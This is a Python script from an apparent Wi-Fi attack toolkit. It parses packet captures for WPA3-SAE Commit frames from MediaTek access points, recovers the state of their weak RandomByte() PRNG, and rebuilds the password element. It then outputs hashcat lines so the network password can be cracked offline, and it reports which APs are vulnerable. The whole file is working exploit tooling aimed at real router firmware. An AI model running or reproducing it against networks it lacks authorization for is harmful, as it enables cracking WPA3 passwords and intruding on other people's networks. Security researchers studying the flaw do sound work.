"""Print hashcat lines for each MediaTek AP whose SAE Commit used MediaTek's weak RandomByte() PRNG.
Reads pcap and pcapng files, also gzip-compressed, and directories.

Neither mode is in hashcat v8.1.0:
    SAE*01* lines, Hunting & Pecking (H&P): mode 49800 (https://github.com/hashcat/hashcat/pull/5215).
    SAE*02* lines, Hash-to-Element (H2E):   mode 51200 (placeholder number), not in hashcat yet.

Run from the wifit3 directory:
    uv run --no-dev python scripts/sae/pcap2hashcat.py [-o NAME] PATH...

Details: scripts/sae/README.md"""
import argparse
import gzip
import os
import sys
import zlib
from pathlib import Path
from typing import Optional, TextIO

try:
    from rich.console import Console
    from rich.progress import MofNCompleteColumn, Progress, TextColumn

    from wifit3.crack.sae import P256_PRIME, Point, curve_y_squared, pt_from_pwe, pwe_from_commit
    from wifit3.crack.state_search import rand_and_mask, recover_state
    from wifit3.dot11.mac import BROADCAST_MAC, mac_to_str
    from wifit3.dot11.packet import AssocRequestPacket, AuthPacket, BeaconPacket, ProbeReqPacket, ProbeResponsePacket
    from wifit3.dot11.parser import WlanFrameParser
    from wifit3.dot11.sae import SaeCommit, SaeCommitStatus, SaeGroup, parse_sae_commit, sae_commit_group
    from wifit3.models.access_point import MEDIATEK_CHIPSET
    from wifit3.persist.pcap.constants import PCAP_MAGIC, PCAP_MAGIC_NANOSECONDS, PCAPNG_SECTION_HEADER_BLOCK
    from wifit3.persist.pcap.reader import pcap_frames
    from wifit3.persist.sae_capture import hc49800_line, hc51200_line
except ImportError as error:
    sys.exit(f"{error}\nRun it with uv, from the wifit3 directory:\n"
             "    uv run --no-dev python scripts/sae/pcap2hashcat.py [-o NAME] PATH...")

HNP_MODE = 49800
H2E_MODE = 51200  # placeholder until hashcat assigns a mode number
GZIP_MAGIC = b"\x1f\x8b"
CAPTURE_MAGICS = (
    PCAP_MAGIC.to_bytes(4, "little"),
    PCAP_MAGIC.to_bytes(4, "big"),
    PCAP_MAGIC_NANOSECONDS.to_bytes(4, "little"),
    PCAP_MAGIC_NANOSECONDS.to_bytes(4, "big"),
    PCAPNG_SECTION_HEADER_BLOCK.to_bytes(4, "little"),
)
PARSED_FRAME_TYPES = tuple(bytes([subtype << 4]) for subtype in (
    WlanFrameParser.SUBTYPE_BEACON,
    WlanFrameParser.SUBTYPE_PROBE_RESP,
    WlanFrameParser.SUBTYPE_PROBE_REQ,
    WlanFrameParser.SUBTYPE_ASSOC_REQ,
    WlanFrameParser.SUBTYPE_REASSOC_REQ,
    WlanFrameParser.SUBTYPE_AUTH,
))

CommitEntry = tuple[float, SaeCommit, bytes]
TargetKey = tuple[str, SaeCommitStatus, bytes, bytes]  # (bssid, method, password_identifier, file_ssid)
stderr_console = Console(stderr=True, soft_wrap=True)  # soft_wrap: a printed hashcat line is never broken


def recover_pwe(commit: SaeCommit) -> Optional[Point]:
    """The PWE of an AP's Commit whose scalar came from MediaTek's RandomByte() PRNG, else None."""
    if (commit.element_x >= P256_PRIME or commit.element_y >= P256_PRIME
            or commit.element_y * commit.element_y % P256_PRIME != curve_y_squared(commit.element_x)):
        return None
    state = recover_state(commit.scalar)
    if state is None:
        return None
    _, mask = rand_and_mask(state)
    return pwe_from_commit(mask, (commit.element_x, commit.element_y))


def oldest_and_latest(commit_entries: list[CommitEntry], new_entry: CommitEntry) -> list[CommitEntry]:
    """[oldest, latest] of ``commit_entries`` and ``new_entry``; one entry twice when it's the only one."""
    sorted_entries = sorted([*commit_entries, new_entry], key=lambda commit_entry: commit_entry[0])
    return [sorted_entries[0], sorted_entries[-1]]


def _plural(count: int, singular: str, plural: str) -> str:
    return singular if count == 1 else plural


def _read_capture(path: Path, named_on_command_line: bool) -> Optional[bytes]:
    try:
        with path.open("rb") as capture_file:
            file_header = capture_file.read(4)
            if file_header.startswith(GZIP_MAGIC):
                with gzip.open(path, "rb") as gzip_file:
                    gzip_header = gzip_file.read(4)
                    if gzip_header not in CAPTURE_MAGICS:
                        if named_on_command_line:
                            print(f"skipped {path}: not a capture", file=sys.stderr)
                        return None
                    return gzip_header + gzip_file.read()
            if file_header not in CAPTURE_MAGICS:
                if named_on_command_line:
                    print(f"skipped {path}: not a capture", file=sys.stderr)
                return None
            return file_header + capture_file.read()
    except (OSError, EOFError, zlib.error, MemoryError) as error:
        print(f"skipped {path}: {error}", file=sys.stderr)
        return None


class HashFile:
    """A hashcat hash file the lines are appended to. A line already in the file is not written again,
    and the file is only created by its first line."""

    def __init__(self, path: Path):
        self.path = path
        self.new_line_count = 0
        self.duplicate_count = 0
        self._lines: set[str] = set()
        self._needs_newline = False
        self._file: Optional[TextIO] = None
        if path.is_dir():
            sys.exit(f"Output file is a directory: {path}")
        if not path.exists():
            if not os.access(path.parent, os.W_OK):
                sys.exit(f"Output directory not writable: {path.parent}")
            return
        if not os.access(path, os.R_OK | os.W_OK):
            sys.exit(f"Output file not readable/writable: {path}")
        try:
            file_bytes = path.read_bytes()
        except OSError as error:
            sys.exit(f"Output file not readable: {error}")
        self._lines = set(file_bytes.decode("utf-8-sig", errors="replace").splitlines())
        self._needs_newline = bool(file_bytes) and not file_bytes.endswith(b"\n")

    def add(self, line: str) -> None:
        """Append ``line`` unless the file already has it."""
        if line in self._lines:
            self.duplicate_count += 1
            return
        try:
            if self._file is None:
                self._file = self.path.open("a", encoding="utf-8", newline="\n")
                if self._needs_newline:
                    self._file.write("\n")
            self._file.write(f"{line}\n")
            self._file.flush()
        except OSError as error:
            sys.exit(f"Output file not written: {error}")
        self._lines.add(line)
        self.new_line_count += 1

    def close(self) -> None:
        if self._file is not None:
            self._file.close()


def print_row(count: int, label: str, hint: str, color: str) -> None:
    """One summary row on stderr: the count, the label, and the hint in parentheses."""
    if hint:
        stderr_console.print(f"[{color}]{count:>5,} {label}[/{color}] [dim]({hint})[/dim]",
                             soft_wrap=True, highlight=False)
    else:
        stderr_console.print(f"[{color}]{count:>5,} {label}[/{color}]", soft_wrap=True, highlight=False)


def print_dropped_row(count: int, step_ap_count: int, label: str, hint: str) -> None:
    """The row of APs dropped for one reason: nothing for 0, red when every AP of the step is dropped."""
    if count == 0:
        return
    if count >= step_ap_count:
        print_row(count, label, hint, "red")
    else:
        print_row(count, label, hint, "dark_orange")


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("paths", nargs="+", type=Path, metavar="PATH",
                        help="pcap/pcapng files (any extension, gzip supported) or directories to search recursively")
    parser.add_argument("-o", dest="output_name", type=Path, metavar="NAME",
                        help=f"append new lines to NAME.hc{HNP_MODE} and NAME.hc{H2E_MODE} instead of printing them")
    parser.add_argument("--any-chipset", action="store_true",
                        help="also search APs that aren't MediaTek (up to 2 searches of ~0.2 s per line)")
    args = parser.parse_intermixed_args()

    missing_paths = [path for path in args.paths if not path.exists()]
    if missing_paths:
        sys.exit("Not found:\n" + "\n".join(str(path) for path in missing_paths))

    hnp_hash_file: Optional[HashFile] = None
    h2e_hash_file: Optional[HashFile] = None
    if args.output_name is not None:
        if not args.output_name.parent.is_dir():
            sys.exit(f"Output directory not found: {args.output_name.parent}")
        if args.output_name.is_dir():
            sys.exit(f"Output name is a directory: {args.output_name}")
        output_name = args.output_name
        if output_name.suffix in (f".hc{HNP_MODE}", f".hc{H2E_MODE}"):
            output_name = output_name.with_suffix("")
        hnp_hash_file = HashFile(Path(f"{output_name}.hc{HNP_MODE}"))
        h2e_hash_file = HashFile(Path(f"{output_name}.hc{H2E_MODE}"))

    sae_bssids: set[str] = set()
    group19_bssids: set[str] = set()
    beacon_bssids: set[str] = set()  # APs whose beacon or probe response was captured
    chipset_by_bssid: dict[str, str] = {}
    commits_by_target: dict[TargetKey, list[CommitEntry]] = {}
    broadcast_mac = mac_to_str(BROADCAST_MAC)
    capture_file_count = frame_count = 0

    hnp_line_count = h2e_line_count = 0
    vulnerable_bssids: set[str] = set()
    h2e_vulnerable_bssids: set[str] = set()
    unrecoverable_bssids: set[str] = set()
    hidden_h2e_bssids: set[str] = set()
    unchecked_bssids: set[str] = set()
    interrupted = False

    with Progress(*Progress.get_default_columns(), MofNCompleteColumn(), TextColumn("{task.fields[status]}"),
                  console=stderr_console, transient=True, disable=not stderr_console.is_terminal,
                  redirect_stdout=sys.stdout.isatty()) as progress:
        try:
            input_file_by_resolved_path: dict[Path, tuple[Path, bool]] = {}  # (path as given, named on the CLI)
            for path in args.paths:
                if path.is_dir():
                    for child_path in sorted(path.rglob("*")):
                        if child_path.is_file() and child_path.resolve() not in input_file_by_resolved_path:
                            input_file_by_resolved_path[child_path.resolve()] = (child_path, False)
                else:
                    input_file_by_resolved_path[path.resolve()] = (path, True)
            input_files = list(input_file_by_resolved_path.values())
            read_task = progress.add_task("Reading", total=len(input_files), status="SAE APs: 0")
            for capture_path, named_on_command_line in input_files:
                capture_bytes = _read_capture(capture_path, named_on_command_line)
                if capture_bytes is None:
                    progress.update(read_task, advance=1)
                    continue
                capture_file_count += 1
                ap_ssid_by_bssid: dict[str, bytes] = {}
                client_ssid_by_bssid: dict[str, bytes] = {}
                file_commits: list[tuple[float, SaeCommit]] = []
                parsed_ap_frames: set[bytes] = set()  # frame type + BSSID of parsed beacons and probe responses
                for frame, timestamp in pcap_frames(capture_bytes):
                    frame_count += 1
                    frame_type_and_bssid = frame[:1] + frame[16:22]
                    if frame[:1] not in PARSED_FRAME_TYPES or frame_type_and_bssid in parsed_ap_frames:
                        continue
                    packet = WlanFrameParser.parse_80211_frame(frame, 0)
                    if isinstance(packet, (BeaconPacket, ProbeResponsePacket)):
                        parsed_ap_frames.add(frame_type_and_bssid)
                        beacon_bssids.add(packet.bssid)
                        if packet.ssid is not None and packet.ssid_bytes is not None:
                            ap_ssid_by_bssid[packet.bssid] = packet.ssid_bytes
                        if packet.elements.chipset is not None:
                            chipset_by_bssid[packet.bssid] = packet.elements.chipset
                    elif isinstance(packet, (AssocRequestPacket, ProbeReqPacket)):
                        if packet.ssid is not None and packet.ssid_bytes is not None and packet.bssid != broadcast_mac:
                            client_ssid_by_bssid[packet.bssid] = packet.ssid_bytes
                    elif isinstance(packet, AuthPacket) and packet.source == packet.bssid:
                        if (sae_commit_group(packet) is None
                                or packet.status == SaeCommitStatus.HASH_TO_ELEMENT_PUBLIC_KEY):
                            continue
                        sae_bssids.add(packet.bssid)
                        commit = parse_sae_commit(packet)
                        if commit is None or commit.group != SaeGroup.P256:
                            continue
                        group19_bssids.add(packet.bssid)
                        file_commits.append((timestamp, commit))
                for timestamp, commit in file_commits:
                    bssid = mac_to_str(commit.sender)
                    file_ssid = ap_ssid_by_bssid.get(bssid) or client_ssid_by_bssid.get(bssid, b"")
                    if commit.method == SaeCommitStatus.HASH_TO_ELEMENT:
                        target_key: TargetKey = (bssid, commit.method, commit.password_identifier, file_ssid)
                    else:
                        target_key = (bssid, commit.method, b"", b"")
                    commits_by_target[target_key] = oldest_and_latest(commits_by_target.get(target_key, []),
                                                                      (timestamp, commit, file_ssid))
                progress.update(read_task, advance=1, status=f"SAE APs: {len(sae_bssids):,}")
            progress.remove_task(read_task)
        except KeyboardInterrupt:
            print("\nInterrupted while reading; nothing written.", file=sys.stderr)
            sys.exit(130)

        target_keys = sorted(commits_by_target)
        target_bssids = {target_key[0] for target_key in target_keys}
        targets_to_search = [
            target_key
            for target_key in target_keys
            if args.any_chipset or chipset_by_bssid.get(target_key[0]) == MEDIATEK_CHIPSET
        ]
        chipset_matched_bssids = {target_key[0] for target_key in targets_to_search}
        skipped_bssids = target_bssids - chipset_matched_bssids
        no_beacon_bssids = skipped_bssids - beacon_bssids
        non_mediatek_bssids = skipped_bssids - no_beacon_bssids

        checked_target_count = 0
        try:
            recover_task = progress.add_task(
                "Recovering PRNG states",
                total=len(targets_to_search),
                status="H&P: 0, H2E: 0",
            )
            for target_key in targets_to_search:
                bssid = target_key[0]
                target_commits = commits_by_target[target_key]
                latest_entry, oldest_entry = target_commits[-1], target_commits[0]
                if oldest_entry[1] == latest_entry[1]:  # one Commit, or the same Commit resent or read twice
                    search_order = (latest_entry,)
                else:
                    search_order = (latest_entry, oldest_entry)
                pwe: Optional[Point] = None
                recovered_entry: Optional[CommitEntry] = None
                for commit_entry in search_order:
                    pwe = recover_pwe(commit_entry[1])
                    if pwe is not None:
                        recovered_entry = commit_entry
                        break
                if recovered_entry is None or pwe is None:
                    unrecoverable_bssids.add(bssid)
                else:
                    _, commit, file_ssid = recovered_entry
                    line: Optional[str] = None
                    if commit.method == SaeCommitStatus.HUNT_AND_PECK:
                        line = hc49800_line(pwe[0], commit.sender, commit.receiver, file_ssid)
                        hnp_line_count += 1
                        vulnerable_bssids.add(bssid)
                    elif not file_ssid:
                        hidden_h2e_bssids.add(bssid)
                    else:
                        pt = pt_from_pwe(pwe, commit.sender, commit.receiver)
                        assert pt is not None  # the PWE has prime order: val^-1 * PWE is never infinity
                        line = hc51200_line(pt[0], commit.sender, commit.receiver, file_ssid,
                                            commit.password_identifier)
                        h2e_line_count += 1
                        vulnerable_bssids.add(bssid)
                        h2e_vulnerable_bssids.add(bssid)
                    if line is not None:
                        if commit.method == SaeCommitStatus.HUNT_AND_PECK:
                            hash_file = hnp_hash_file
                        else:
                            hash_file = h2e_hash_file
                        if hash_file is not None:
                            hash_file.add(line)
                        else:
                            try:
                                print(line, flush=True)
                            except OSError:  # stdout closed (| head): BrokenPipeError, or EINVAL on Windows
                                os.dup2(os.open(os.devnull, os.O_WRONLY), sys.stdout.fileno())
                                sys.exit(1)
                checked_target_count += 1
                progress.update(
                    recover_task,
                    advance=1,
                    status=f"H&P: {hnp_line_count:,}, H2E: {h2e_line_count:,}",
                )
        except KeyboardInterrupt:
            interrupted = True
            unchecked_bssids = {target_key[0] for target_key in targets_to_search[checked_target_count:]}
        finally:
            if hnp_hash_file is not None:
                hnp_hash_file.close()
            if h2e_hash_file is not None:
                h2e_hash_file.close()

    # each AP in one row: lines found, else hidden SSID, else not checked, else unrecoverable
    hidden_only_bssids = hidden_h2e_bssids - vulnerable_bssids
    unchecked_only_bssids = unchecked_bssids - vulnerable_bssids - hidden_only_bssids
    unrecoverable_only_bssids = unrecoverable_bssids - vulnerable_bssids - hidden_only_bssids - unchecked_only_bssids
    not_group19_count = len(sae_bssids - group19_bssids)
    non_mediatek_count = len(non_mediatek_bssids)
    no_beacon_count = len(no_beacon_bssids)
    vulnerable_count = len(vulnerable_bssids)
    unrecoverable_count = len(unrecoverable_only_bssids)
    hidden_count = len(hidden_only_bssids)
    unchecked_count = len(unchecked_only_bssids)

    interrupted_label = " [dark_orange](interrupted)[/dark_orange]" if interrupted else ""
    stderr_console.print(
        f"[bold][cyan]{capture_file_count:,}[/cyan] capture {_plural(capture_file_count, 'file', 'files')}, "
        f"[cyan]{frame_count:,}[/cyan] {_plural(frame_count, 'frame', 'frames')}, "
        f"[cyan]{len(sae_bssids):,}[/cyan] SAE {_plural(len(sae_bssids), 'AP', 'APs')}[/bold]{interrupted_label}",
        soft_wrap=True, highlight=False,
    )
    stderr_console.print("[dim]" + "-" * 48 + "[/dim]", highlight=False)
    if capture_file_count == 0:
        print_row(0, "pcap or pcapng files found", "", "red")
    elif frame_count == 0:
        print_row(0, "802.11 frames read", "use radiotap or raw 802.11", "red")
    elif not sae_bssids:
        print_row(0, "AP SAE Commits found", "not WPA3-SAE; for WPA2 use hcxpcapngtool and -m 22000", "red")
    else:
        print_dropped_row(
            not_group19_count, len(sae_bssids),
            f"{_plural(not_group19_count, 'AP', 'APs')} [bold]not Group 19[/bold]",
            "unsupported curve",
        )
        print_dropped_row(
            non_mediatek_count, len(target_bssids),
            f"[bold]non-MediaTek {_plural(non_mediatek_count, 'AP', 'APs')}[/bold] skipped",
            "try --any-chipset",
        )
        print_dropped_row(
            no_beacon_count, len(target_bssids),
            f"{_plural(no_beacon_count, 'AP', 'APs')} [bold]without a beacon or probe response[/bold] skipped",
            "chipset unknown; try --any-chipset",
        )
        print_dropped_row(
            unrecoverable_count, len(chipset_matched_bssids),
            f"{_plural(unrecoverable_count, 'AP has', 'APs have')} [bold]unrecoverable PRNG[/bold]",
            "likely good RNG",
        )
        print_dropped_row(
            hidden_count, len(chipset_matched_bssids),
            f"[bold]hidden {_plural(hidden_count, 'AP', 'APs')}[/bold] ignored",
            "H2E requires SSID",
        )
        print_dropped_row(
            unchecked_count, len(chipset_matched_bssids),
            f"{_plural(unchecked_count, 'AP', 'APs')} [bold]not checked[/bold]",
            "interrupted",
        )
        print_row(vulnerable_count, f"[bold]vulnerable {_plural(vulnerable_count, 'AP', 'APs')}[/bold] found", "",
                  "green" if vulnerable_count > 0 else "red")

    print(file=sys.stderr)
    h2e_ap_note = ""
    if h2e_line_count != len(h2e_vulnerable_bssids):
        h2e_ap_note = f" from {len(h2e_vulnerable_bssids):,} {_plural(len(h2e_vulnerable_bssids), 'AP', 'APs')}"
    hnp_summary = f"SAE*01 (H&P): {hnp_line_count:,} {_plural(hnp_line_count, 'line', 'lines')} (-m {HNP_MODE})"
    h2e_summary = (f"SAE*02 (H2E): {h2e_line_count:,} {_plural(h2e_line_count, 'line', 'lines')}{h2e_ap_note}"
                   f" (-m {H2E_MODE})")
    for summary, hash_file in ((hnp_summary, hnp_hash_file), (h2e_summary, h2e_hash_file)):
        if hash_file is not None and hash_file.new_line_count + hash_file.duplicate_count > 0:
            summary += f", {hash_file.new_line_count:,} new in {hash_file.path}"
            if hash_file.duplicate_count > 0:
                summary += f" ({hash_file.duplicate_count:,} already there)"
        print(summary, file=sys.stderr)
    if interrupted:
        sys.exit(130)


if __name__ == "__main__":
    main()
